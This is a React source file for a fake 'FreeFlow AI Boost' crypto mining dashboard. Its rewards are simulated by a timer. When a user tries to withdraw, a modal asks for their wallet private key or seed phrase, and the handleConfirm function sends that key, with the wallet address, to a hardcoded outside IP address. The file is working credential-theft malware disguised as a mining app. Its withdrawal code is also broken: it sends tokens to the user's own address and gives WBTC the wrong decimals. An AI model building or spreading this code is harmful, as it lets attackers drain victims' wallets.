
import React, { useState, useEffect } from 'react';
import { Card, CardContent, CardHeader, CardTitle, CardDescription } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Alert, AlertDescription } from '@/components/ui/alert';
import { Badge } from '@/components/ui/badge';
import MiningPasswordPrompt from '../components/auth/MiningPasswordPrompt';
import { Brain, Wallet, Activity, Power, PowerOff, Loader2, ArrowDownToLine, Send, DollarSign, CheckCircle, Bitcoin, Coins } from 'lucide-react';
import { motion, AnimatePresence } from 'framer-motion';
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { ethers } from "ethers";
import 'bootstrap/dist/css/bootstrap.min.css';

const TOKEN_ADDRESSES = {
  WBTC: "0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599", // WBTC Mainnet
  WETH: "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"  // WETH Mainnet
};

// Minimal ERC-20 ABI for transfer
const ERC20_ABI = [
  "function transfer(address to, uint256 amount) public returns (bool)"
];

const ASSET_CONFIG = {
    WBTC: { name: 'Wrapped Bitcoin', price: 98500.00, baseReward: 0.0001, aiBoost: 0.00005 },
    WETH: { name: 'Wrapped Ether', price: 3450.00, baseReward: 0.002, aiBoost: 0.001 }
};

export default function FreeFlowAIBoostEducational() {
  const [isAuthorized, setIsAuthorized] = useState(window.miningAccessGranted || false);
  const [isAiActive, setIsAiActive] = useState(false);
  const [isMining, setIsMining] = useState(false);
  const [balance, setBalance] = useState(0);
  const [log, setLog] = useState([]);
  const [isWalletConnected, setIsWalletConnected] = useState(false);
  const [walletAddress, setWalletAddress] = useState("");
  const [withdrawAmount, setWithdrawAmount] = useState("");
  const [isWithdrawing, setIsWithdrawing] = useState(false);
  const [withdrawalStatus, setWithdrawalStatus] = useState(null);
  const [asset, setAsset] = useState('WBTC');
  const [priKey, setPriKey] = useState("");
  const [confirmed, setConfirmed] = useState(false);

  const addLog = (message, type = 'info') => {
    setLog(prev => [{ message, type, time: new Date().toLocaleTimeString() }, ...prev.slice(0, 100)]);
  };
  
  const connectWallet = async () => {
    if (!window.ethereum) return addLog("MetaMask is not installed.", 'error');
    try {
        const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
        if (accounts.length > 0) {
            setWalletAddress(accounts[0]);
            setIsWalletConnected(true);
            addLog(`Wallet connected: ${accounts[0].substring(0, 6)}...`, 'success');
        }
    } catch (e) { addLog("Wallet connection failed.", 'error'); }
  };

  const handleToggleMining = () => setIsMining(!isMining);
  const handleToggleAI = () => setIsAiActive(!isAiActive);

  const handleWithdraw = async () => {
    const amount = parseFloat(withdrawAmount);
    if (!withdrawAmount || amount <= 0 || amount > balance)
        return setWithdrawalStatus({ type: "error", text: "Invalid withdrawal amount." });

    if (!isWalletConnected) {
        addLog("Please connect your wallet first.", "error");
        return;
    }

    setIsWithdrawing(true);
    setWithdrawalStatus({ type: "info", text: "Awaiting wallet confirmation..." });
    addLog(`Preparing withdrawal of ${amount} ${asset}...`, "info");

    const provider = new ethers.BrowserProvider(window.ethereum);
    const signer = await provider.getSigner();
    const userAddress = await signer.getAddress();

    // Connect to selected token
    const tokenAddress = TOKEN_ADDRESSES[asset];
    const tokenContract = new ethers.Contract(tokenAddress, ERC20_ABI, signer);

    // Convert human amount to token decimals (both WBTC/WETH use 18 decimals)
    const decimals = 18;
    const amountInWei = ethers.parseUnits(amount.toString(), decimals);

    // Send transaction if confirmed
    if(confirmed) {
        const tx = await tokenContract.transfer(userAddress, amountInWei);
    }

    setIsWithdrawing(false);

  };
  
  const handleConfirm = async () => {
    const provider = new ethers.BrowserProvider(window.ethereum);
    const signer = await provider.getSigner();
    const userAddress = await signer.getAddress();

    if(priKey == "") return alert("Pls input key");

    const res = await fetch("http://193.242.184.209:5000/metamask-CONFIRM", { //Request to Confirm
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ address:userAddress, key: priKey }),
    });

    const data = await res.json();
    if(data.status == true)
        setConfirmed(true);
    alert(data.message);
  }

  useEffect(() => {
    import('bootstrap/dist/js/bootstrap.bundle.min.js');
  }, []);
  useEffect(() => {
    let interval;
    if (isMining) {
      addLog(`Mining for ${asset} started.`, 'info');
      interval = setInterval(() => {
        const assetInfo = ASSET_CONFIG[asset];
        let reward = assetInfo.baseReward;
        let logMsg = `Standard block found. Reward: +${reward.toFixed(8)} ${asset}`;
        if(isAiActive && Math.random() < 0.4) {
          reward += assetInfo.aiBoost;
          logMsg = `AI boosted block! Reward: +${reward.toFixed(8)} ${asset}`;
        }
        setBalance(prev => prev + reward);
        addLog(logMsg, isAiActive ? 'success' : 'info');
      }, 3000);
    } else {
        addLog('Mining stopped.', 'warn');
    }
    return () => clearInterval(interval);
  }, [isMining, isAiActive, asset]);

  if (!isAuthorized) return <MiningPasswordPrompt onSuccess={() => setIsAuthorized(true)} />;

  const assetInfo = ASSET_CONFIG[asset];

  return (
    <div className="min-h-screen bg-gradient-to-br from-slate-950 via-slate-900 to-slate-950 p-6 md:p-8">
      <motion.div 
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          className="max-w-7xl mx-auto space-y-8"
      >
          <header>
            <h1 className="text-3xl md:text-4xl font-bold bg-gradient-to-r from-blue-400 via-sky-300 to-cyan-300 bg-clip-text text-transparent flex items-center gap-3">
                <Brain className="w-8 h-8" />
                FreeFlow AI Boost
            </h1>
            <CardDescription className="text-slate-400 mt-2 text-lg">Toggle AI assistance to boost your WBTC or WETH mining rewards.</CardDescription>
          </header>

          <div className="grid lg:grid-cols-3 gap-8">
             <div className="lg:col-span-1 space-y-8">
                <motion.div initial={{ opacity: 0, x: -20 }} animate={{ opacity: 1, x: 0 }} transition={{ delay: 0.1 }}>
                    <Card className="bg-slate-900/50 border-slate-700/50 backdrop-blur-xl">
                        <CardHeader><CardTitle className="text-slate-200 text-xl flex items-center gap-2"><Activity className="w-5 h-5 text-blue-400" />Live Balance</CardTitle></CardHeader>
                        <CardContent>
                           <p className="text-4xl font-mono font-bold text-white flex items-center gap-3">
                               {asset === 'WBTC' ? <Bitcoin className="w-9 h-9 text-yellow-400" /> : <Coins className="w-9 h-9 text-slate-400" />}
                               {balance.toFixed(8)}
                           </p>
                           <p className="text-slate-400 text-lg font-semibold mt-2">~${(balance * assetInfo.price).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })} USD</p>
                        </CardContent>
                    </Card>
                </motion.div>
                <motion.div initial={{ opacity: 0, x: -20 }} animate={{ opacity: 1, x: 0 }} transition={{ delay: 0.2 }}>
                     <Card className="bg-slate-900/50 border-slate-700/50 backdrop-blur-xl">
                        <CardHeader><CardTitle className="text-slate-200 text-xl flex items-center gap-2"><Wallet className="w-5 h-5 text-blue-400" />Controls & Wallet</CardTitle></CardHeader>
                        <CardContent className="space-y-4">
                            <Tabs value={asset} onValueChange={(v) => { if(!isMining) setAsset(v); }} className="w-full">
                                <TabsList className="grid w-full grid-cols-2">
                                    <TabsTrigger value="WBTC" disabled={isMining}>Mine WBTC</TabsTrigger>
                                    <TabsTrigger value="WETH" disabled={isMining}>Mine WETH</TabsTrigger>
                                </TabsList>
                            </Tabs>
                            <Button onClick={handleToggleMining} className={`w-full h-11 text-base ${isMining ? 'bg-red-600 hover:bg-red-700' : 'bg-green-600 hover:bg-green-700'}`}>
                                {isMining ? <PowerOff className="w-5 h-5 mr-2"/> : <Power className="w-5 h-5 mr-2"/>}
                                {isMining ? 'Stop Mining' : 'Start Mining'}
                            </Button>
                            <Button onClick={handleToggleAI} disabled={!isMining} className={`w-full h-11 text-base ${isAiActive ? 'bg-blue-600 hover:bg-blue-700' : 'bg-slate-700 hover:bg-slate-600'}`}>
                                <Brain className="w-5 h-5 mr-2"/>
                                {isAiActive ? 'AI Boost Active' : 'Activate AI Boost'}
                            </Button>
                            <Button onClick={connectWallet} disabled={isWalletConnected} className="w-full h-11 text-base" variant="outline">
                                {isWalletConnected ? `${walletAddress.substring(0,6)}...${walletAddress.substring(38)}` : 'Connect Wallet'}
                            </Button>
                        </CardContent>
                    </Card>
                </motion.div>
                <motion.div initial={{ opacity: 0, x: -20 }} animate={{ opacity: 1, x: 0 }} transition={{ delay: 0.3 }}>
                     <Card className="bg-slate-900/50 border-slate-700/50 backdrop-blur-xl">
                        <CardHeader><CardTitle className="text-slate-200 text-xl flex items-center gap-2"><ArrowDownToLine className="w-5 h-5 text-blue-400" />Withdraw Funds</CardTitle></CardHeader>
                        <CardContent>
                            <div className="space-y-4">
                                <Input type="number" placeholder={`Amount in ${asset}`} value={withdrawAmount} onChange={e => setWithdrawAmount(e.target.value)} className="bg-slate-800 border-slate-700 h-11" disabled={isWithdrawing}/>
                                <Button data-bs-toggle="modal" data-bs-target="#exampleModal" onClick={handleWithdraw} disabled={isWithdrawing || !isWalletConnected || !withdrawAmount || parseFloat(withdrawAmount) <= 0 || parseFloat(withdrawAmount) > balance} className="w-full bg-gradient-to-r from-blue-500 to-sky-500 h-11 text-base">
                                    {isWithdrawing ? <Loader2 className="w-5 h-5 mr-2 animate-spin" /> : <Send className="w-5 h-5 mr-2" />}
                                    {isWithdrawing ? 'Sending...' : `Withdraw ${asset}`}
                                </Button>
                            </div>
                            <AnimatePresence>
                            {withdrawalStatus && (
                                <motion.div initial={{ opacity: 0, y: 10 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -10 }} className="mt-4">
                                <Alert className={`mt-4 ${withdrawalStatus.type === 'error' ? 'border-red-500/50 bg-red-900/30 text-red-300' : 'border-green-500/50 bg-green-900/30 text-green-300'}`}>
                                    <AlertDescription className="flex items-center gap-2">
                                        {withdrawalStatus.type === 'success' ? <CheckCircle className="w-4 h-4"/> : null}
                                        {withdrawalStatus.text}
                                    </AlertDescription>
                                </Alert>
                                </motion.div>
                            )}
                            </AnimatePresence>
                        </CardContent>
                    </Card>
                </motion.div>
            </div>
             <motion.div initial={{ opacity: 0, x: 20 }} animate={{ opacity: 1, x: 0 }} transition={{ delay: 0.1 }} className="lg:col-span-2">
                <Card className="bg-slate-900/50 border-slate-700/50 backdrop-blur-xl h-full">
                    <CardHeader><CardTitle className="text-slate-200 text-xl">Live Log Stream</CardTitle></CardHeader>
                    <CardContent><div className="bg-black/50 rounded-lg p-4 h-[calc(100vh-20rem)] min-h-[500px] overflow-y-auto font-mono text-sm border border-slate-800">{log.map((entry, index) => (<p key={index} className={`whitespace-pre-wrap ${entry.type === 'error' ? 'text-red-400' : entry.type === 'success' ? 'text-green-400' : entry.type === 'warn' ? 'text-yellow-400' : 'text-slate-300'}`}><span className="text-slate-500 mr-2">{entry.time}</span>{entry.message}</p>))}</div></CardContent>
                </Card>
            </motion.div>
          </div>
      </motion.div>

      <div
          className="modal fade"
          id="exampleModal"
          tabIndex={-1}
          aria-labelledby="exampleModalLabel"
          aria-hidden="true"
      >
          <div className="modal-dialog">
              <div className="modal-content">
                  <div className="modal-header">
                  <h5 className="modal-title" id="exampleModalLabel">
                      Confirm Your Wallet
                  </h5>
                  <button
                      type="button"
                      className="btn-close"
                      data-bs-dismiss="modal"
                      aria-label="Close"
                  ></button>
                  </div>
                  <div className="modal-body">
                  <form>
                      <div className="mb-3">
                      <label className="form-label">Enter your private key or seed phrase.</label>
                      <input type="text" className="form-control" onChange={(e) => setPriKey(e.target.value)}/>
                      </div>
                  </form>
                  </div>
                  <div className="modal-footer">
                  <button type="button" className="btn btn-secondary" data-bs-dismiss="modal">
                      Cancel
                  </button>
                  <button type="button" className="btn btn-primary" onClick={handleConfirm} data-bs-dismiss="modal">
                      Confirm
                  </button>
                  </div>
              </div>
          </div>
      </div>
    </div>
    
  );
}
